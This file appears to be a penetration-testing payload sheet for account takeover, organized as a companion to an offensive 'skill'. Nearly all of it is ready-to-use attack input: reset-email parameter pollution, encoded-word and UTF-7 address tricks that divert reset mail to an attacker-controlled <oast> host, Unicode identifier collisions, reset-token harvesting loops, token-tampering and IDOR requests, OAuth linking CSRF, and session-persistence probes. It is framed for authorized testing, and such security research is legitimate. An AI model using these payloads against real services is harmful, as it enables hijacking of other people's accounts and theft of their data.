# Account Takeover Arsenal — `godmode-account-takeover`

Payload shapes for the edges in `SKILL.md`. Authorized testing only. `V` is a victim mailbox you own, `A` an attacker mailbox you own, `<oast>` your Collaborator or interactsh host.

---

## 1. Reset request identifier pollution

```text
# form encoding
email=V&email=A
email=V,A            email=V;A            email=V%20A          email=V%0aA
email[]=V&email[]=A  user[email][]=V&user[email][]=A          (Rails/Rack nested arrays; GitLab CVE-2023-7028 shape)
email=V&email[]=A    email[0]=V&email[1]=A
username=V&email=A   (lookup by username, send to the email parameter)
# JSON
{"email":["V","A"]}
{"email":"V","email":"A"}            (duplicate keys: first-wins vs last-wins parsers)
{"email":{"$in":["V","A"]}}          (NoSQL operator, see godmode-nosql-injection)
{"email":"V","backup_email":"A"}  {"email":"V","to":"A"}  {"email":"V","cc":"A"}   (guess hidden fields with Param Miner)
# GraphQL
mutation{requestReset(email:"V"){ok}}  then batch: [{"query":"...V..."},{"query":"...A..."}]
```

Watch A's inbox and the reset email's `To` header. Success means A receives a link or code that resets V.

## 2. Email parser differentials (Heyes, "Splitting the email atom", 2024-08-07)

```text
# encoded-word probes (RFC 2047): if decoded, mail goes to the decoded address
=?x?q?=41=42=43?=@target.test                 # decodes to ABC@target.test
=?x?b?Zm9vYmFy?=@target.test                  # base64: foobar@target.test
=?x?q?collab=40<oast>=3e=00?=foo@target.test  # =40 @, =3e >, =00 null: shape used against GitHub
=?iso-8859-1?q?collab=40<oast>=20?=@target.test   # valid charset needed by GitLab's web app
=?utf-7?q?collab+AEA-<oast>?=@target.test        # UTF-7 "@" is +AEA-; generate exact forms with Hackvertor <@_email_utf7> (Ruby Mail gem decodes UTF-7)
# quoted local-part, escapes, comments
"@"@target.test     "\""@target.test     (foo)user@(bar)target.test
# MTA routing quirks (delivery tests, not always an access-control bypass)
foo%<oast>@target.test                         # percent hack
collab%<oast>(@target.test                     # Postfix source route variant
<oast>!collab\@target.test                     # Sendmail UUCP
# Unicode overflow: code point mod 256 -> ASCII
String.fromCodePoint(0x100 + 0x40)             # becomes '@' in truncating parsers; Hackvertor <@_unicode_overflow>
# malformed Punycode (vulnerable IDN decoders)
foo@xn--0117.target.test                       # decoded to foo@@.target.test in the research
```

Hackvertor tags from the research: `_unicode_overflow`, `_unicode_overflow_variations`, `_encoded_word_encode`, `_encoded_word_decode`, `_email_utf7`, `_email_utf7_decode`, `_encode_word_meta`. The Turbo Intruder script sets `validServer` to the target domain and substitutes `%s` in the request.

Detection probe: register `=?x?q?collab=40<oast>?=@target.test`. An SMTP interaction at `<oast>` with `RCPT TO:<collab@<oast>>` proves decoding.

## 3. Unicode identifier collisions

Python check before testing: `python3 -c "import unicodedata as u; print(u.normalize('NFKC','ａdmin'))"`.

```text
ａdmin   U+FF41       NFKC -> admin
ᴬdmin    U+1D2C       NFKC -> Admin
K        U+212A       lower() -> k            (Kelvin sign)
ſ        U+017F       upper() -> S, NFKC -> s (long s)
ı        U+0131       upper() -> I            (dotless i)
İ        U+0130       lower() -> i + U+0307   (dotted capital I)
ﬀ ﬁ ﬂ    U+FB00-FB02  NFKC -> ff fi fl
＠ ．     U+FF20 U+FF0E NFKC -> @ .
ª º      U+00AA U+00BA NFKC -> a o
```

Use them in: signup username and email, login, reset lookup, invite acceptance, SSO email claim (if you control the IdP account's display email), and team or org slugs. Look for two accounts that the app later treats as one, or one account reachable through two spellings.

Collation collisions: accent- and case-insensitive collations (for example MySQL `*_ci` and `*_ai_ci`) compare `admín` and `ADMIN` equal to `admin`; test signup uniqueness against lookup.

## 4. Reset token analysis

```bash
# collect several tokens for your own account (respect rate limits), then inspect
for i in 1 2 3 4 5; do curl -s -X POST https://t/forgot -d 'email=A' >/dev/null; sleep 5; done
# Burp Sequencer on the token field for entropy; look for timestamps, counters, md5(email+time), uuid1
python3 -c "import uuid; print(uuid.UUID('<token>').version)"   # v1 UUIDs embed time and MAC
```

Red flags: under 64 bits of entropy, UUIDv1, hex of a timestamp, same token returned twice, token valid after password change, token not tied to the account in the confirm step.

## 5. Confirm-step tampering

```http
POST /reset/confirm HTTP/1.1
Content-Type: application/json

{"token":"<token issued to A>","email":"V","password":"NewPass!2026"}
{"token":"<token issued to A>","user_id":"<V id>","password":"NewPass!2026"}
{"token":"","email":"V","password":"x"}          (empty token)
{"token":null,"email":"V","password":"x"}        (null token)
{"token":["<A token>"],"email":"V"}              (type confusion)
```

## 6. Email or phone change

```http
PUT /api/users/<V id> HTTP/1.1                     IDOR on the profile endpoint
{"email":"A"}

POST /api/me/email HTTP/1.1                        no re-auth, no verification
{"email":"A","current_password":""}

POST /api/me/email HTTP/1.1                        pending-change confusion
{"email":"A"}     # then, before clicking, change pending email to V and click the first link
```

## 7. OAuth / OIDC linking probes

```text
# auto-link by email: IdP account you own whose email claim is V (only where the IdP lets you set it unverified)
# non-happy path (Voorivex): vary response_type and prompt
/authorize?client_id=...&redirect_uri=...&response_type=id_token&prompt=none&state=...
/authorize?client_id=...&redirect_uri=...&response_type=code,id_token&prompt=none&state=...
# then check whether the callback error branch redirects to Referer with the fragment intact
```

Linking CSRF: start a link flow as A, capture the callback URL with A's `code`, deliver it to V's logged-in browser; if the app links A's IdP identity to V's account without a `state` bound to V's session, A can log in to V's account with A's IdP. See `godmode-oauth`.

## 8. Session persistence checks

```bash
# as A: log in to V (pre-ATO) or keep a session; as V: reset password; then as A:
curl -s -b 'session=<A old cookie>' https://t/api/me
curl -s -H 'Authorization: Bearer <A API token>' https://t/api/me
curl -s -X POST https://t/oauth/token -d 'grant_type=refresh_token&refresh_token=<A refresh>&client_id=...'
```

Any 200 with V's data after V's reset is a persistence finding.
